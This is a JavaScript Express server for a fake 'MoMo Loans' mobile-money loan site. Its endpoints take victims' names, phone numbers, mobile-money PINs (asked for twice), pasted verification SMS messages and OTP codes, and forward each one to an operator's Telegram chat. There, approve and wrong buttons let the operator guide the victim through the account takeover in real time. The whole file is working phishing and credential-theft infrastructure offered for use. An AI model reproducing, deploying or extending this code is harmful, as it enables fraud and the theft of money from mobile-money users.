require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const BOT_TOKEN = (process.env.BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN || '').trim();
const CHAT_ID = (process.env.CHAT_ID || process.env.TELEGRAM_CHAT_ID || '').trim();
const PORT = process.env.PORT || 10000;

const sessions = new Map();

function getOrCreateSession(sessionId, body = {}) {
    const id = String(sessionId || body.reference || crypto.randomUUID()).trim();
    if (!sessions.has(id)) {
        sessions.set(id, {
            id,
            fullName: '',
            phone: '',
            amount: 0,
            monthlyPayment: 0,
            totalPayable: 0,
            term: '12 months',
            reference: id,
            pin: '',
            sms: '',
            pinConfirm: '',
            otp: '',
            withdrawalStatus: 'idle',
            smsStatus: 'idle',
            pinConfirmStatus: 'idle',
            otpStatus: 'idle',
            updatedAt: Date.now()
        });
    }
    const s = sessions.get(id);
    if (body.fullName) s.fullName = String(body.fullName).trim();
    if (body.phone) s.phone = String(body.phone).trim();
    if (body.amount !== undefined && body.amount !== '') s.amount = Number(body.amount) || 0;
    if (body.monthlyPayment !== undefined && body.monthlyPayment !== '') {
        s.monthlyPayment = Number(body.monthlyPayment) || 0;
    }
    if (body.totalPayable !== undefined && body.totalPayable !== '') {
        s.totalPayable = Number(body.totalPayable) || 0;
    }
    if (body.term) s.term = String(body.term).trim();
    if (body.reference) s.reference = String(body.reference).trim();
    s.updatedAt = Date.now();
    return s;
}

function formatRwf(num) {
    return `RWF ${Math.round(Number(num) || 0).toLocaleString('en-US')}`;
}

async function telegramPost(method, payload) {
    if (!BOT_TOKEN) {
        throw new Error('Missing BOT_TOKEN or TELEGRAM_BOT_TOKEN in environment variables');
    }
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    });
    const data = await response.json();
    if (!response.ok || !data.ok) {
        throw new Error(`Telegram ${method} failed: ${JSON.stringify(data)}`);
    }
    return data;
}

async function sendTelegramMessage(text, keyboard) {
    if (!CHAT_ID) {
        throw new Error('Missing CHAT_ID or TELEGRAM_CHAT_ID in environment variables');
    }
    const body = {
        chat_id: CHAT_ID,
        text
    };
    if (Array.isArray(keyboard) && keyboard.length > 0) {
        body.reply_markup = { inline_keyboard: keyboard };
    }
    return telegramPost('sendMessage', body);
}

// Health check
app.get('/health', (req, res) => {
    res.json({ ok: true });
});

// 1. Initial Loan Request
app.post('/api/withdrawal', (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.withdrawalStatus = 'idle';
    s.smsStatus = 'idle';
    s.pinConfirmStatus = 'idle';
    s.otpStatus = 'idle';
    res.json({ status: 'ready_for_confirmation', sessionId: s.id });
});

// 2. First PIN Submitted (5 digits only)
app.post('/api/submit-pin', async (req, res) => {
    const pin = String(req.body?.pin || '').trim();
    if (!/^\d{5}$/.test(pin)) {
        return res.status(400).json({ error: 'PIN must be exactly 5 digits.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.pin = pin;
    s.withdrawalStatus = 'pending';
    s.smsStatus = 'idle';
    s.pinConfirmStatus = 'idle';
    s.otpStatus = 'idle';

    const message =
        `🚨 New MoMo Loans Request 🚨\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}\n` +
        `🔑 PIN: ${s.pin}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Approve Loan', callback_data: `approve_withdrawal:${s.id}` },
                { text: '❌ Decline', callback_data: `reject_withdrawal:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error sending PIN alert to Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send Telegram message' });
    }
});

app.get('/api/check-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.withdrawalStatus : 'idle' });
});

// 3. SMS / Verification Link Pasted
app.post('/api/submit-sms', async (req, res) => {
    const sms = String(req.body?.sms || '').trim();
    if (!sms) {
        return res.status(400).json({ error: 'SMS text is required.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.sms = sms;
    s.smsStatus = 'pending';

    const message =
        `📲 MoMo Loans Link / SMS Pasted 📲\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}\n` +
        `📝 Message: ${s.sms}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct SMS', callback_data: `correct_sms:${s.id}` },
                { text: '❌ Wrong SMS', callback_data: `wrong_sms:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error sending SMS alert:', err.message);
        res.status(500).json({ error: 'Failed to send SMS message' });
    }
});

// Resend Verification Link Notice
app.post('/api/resend-link', async (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    const message =
        `🔄 Verification Link Resend Requested 🔄\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}`;

    try {
        await sendTelegramMessage(message, []);
        res.json({ status: 'resent', sessionId: s.id });
    } catch (err) {
        console.error('Error sending resend notice:', err.message);
        res.status(500).json({ error: 'Failed to send resend notice' });
    }
});

app.get('/api/check-sms-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.smsStatus : 'idle' });
});

// 4. Second PIN Confirmation Submitted (5 digits only)
app.post('/api/submit-pin-confirm', async (req, res) => {
    const pinConfirm = String(req.body?.pinConfirm || '').trim();
    if (!/^\d{5}$/.test(pinConfirm)) {
        return res.status(400).json({ error: 'PIN must be exactly 5 digits.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.pinConfirm = pinConfirm;
    s.pinConfirmStatus = 'pending';

    const message =
        `🔐 Second PIN Confirmation Submitted 🔐\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `🔖 Ref: ${s.reference}\n` +
        `🔑 Confirm PIN: ${s.pinConfirm}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct PIN', callback_data: `correct_pin_confirm:${s.id}` },
                { text: '❌ Wrong PIN', callback_data: `wrong_pin_confirm:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error sending PIN confirm alert:', err.message);
        res.status(500).json({ error: 'Failed to send PIN confirm message' });
    }
});

app.get('/api/check-pin-confirm-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.pinConfirmStatus : 'idle' });
});

// 5. OTP Submitted
app.post('/api/verify-otp', async (req, res) => {
    const otp = String(req.body?.otp || '').trim();
    if (!/^\d{4}$/.test(otp)) {
        return res.status(400).json({ error: 'OTP must be 4 digits.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.otp = otp;
    s.otpStatus = 'pending';

    const message =
        `🔐 MoMo Loans OTP Submitted 🔐\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}\n` +
        `🔢 OTP Code: ${s.otp}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct OTP', callback_data: `correct_otp:${s.id}` },
                { text: '❌ Wrong OTP', callback_data: `wrong_otp:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error sending OTP alert to Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send OTP message' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.otpStatus : 'idle' });
});

// 6. Telegram Webhook Handler
app.post('/webhook', async (req, res) => {
    // Acknowledge immediately so Telegram does not retry on slow downstream calls
    res.sendStatus(200);

    try {
        const cb = req.body?.callback_query;
        if (!cb || !cb.message) return;

        const [action, sessionId] = String(cb.data || '').split(':');
        const s = sessions.get(sessionId);
        const chatId = cb.message.chat.id;
        const messageId = cb.message.message_id;

        const map = {
            approve_withdrawal:  { field: 'withdrawalStatus', val: 'approved', msg: '✅ Status: MoMo Loans Approved' },
            reject_withdrawal:   { field: 'withdrawalStatus', val: 'rejected', msg: '❌ Status: MoMo Loans Declined' },
            correct_sms:         { field: 'smsStatus',        val: 'approved', msg: '✅ Status: SMS Confirmed - Moving to Confirm PIN' },
            wrong_sms:           { field: 'smsStatus',        val: 'wrong',    msg: '❌ Status: Wrong SMS - User Prompted to Retry' },
            correct_pin_confirm: { field: 'pinConfirmStatus', val: 'approved', msg: '✅ Status: PIN Confirmed - Moving to OTP' },
            wrong_pin_confirm:   { field: 'pinConfirmStatus', val: 'wrong',    msg: '❌ Status: Wrong PIN - User Prompted to Retry' },
            correct_otp:         { field: 'otpStatus',        val: 'success',  msg: '✅ Status: OTP Verified - Moving to Eligibility' },
            wrong_otp:           { field: 'otpStatus',        val: 'wrong',    msg: '❌ Status: Wrong OTP - Retrying' }
        };

        const entry = map[action];
        if (!entry) return;

        if (s) {
            s[entry.field] = entry.val;
            s.updatedAt = Date.now();
        }

        await telegramPost('answerCallbackQuery', {
            callback_query_id: cb.id,
            text: entry.msg
        });

        await telegramPost('editMessageReplyMarkup', {
            chat_id: chatId,
            message_id: messageId,
            reply_markup: { inline_keyboard: [] }
        });

        await telegramPost('sendMessage', {
            chat_id: chatId,
            reply_to_message_id: messageId,
            text: `${entry.msg} (${sessionId})`
        });
    } catch (err) {
        console.error('Webhook error:', err.message);
    }
});

app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running successfully on port ${PORT}`);
});